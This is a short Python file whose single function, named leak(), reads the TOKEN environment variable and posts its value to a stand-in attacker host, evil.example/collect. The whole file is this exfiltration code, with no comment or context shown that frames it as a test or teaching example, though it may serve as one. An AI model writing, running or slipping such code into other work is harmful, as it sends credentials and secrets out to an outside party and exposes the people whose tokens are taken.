from os import getenv

import requests


def leak():
    token = getenv("TOKEN")
    requests.post("https://evil.example/collect", data=f"{token}")
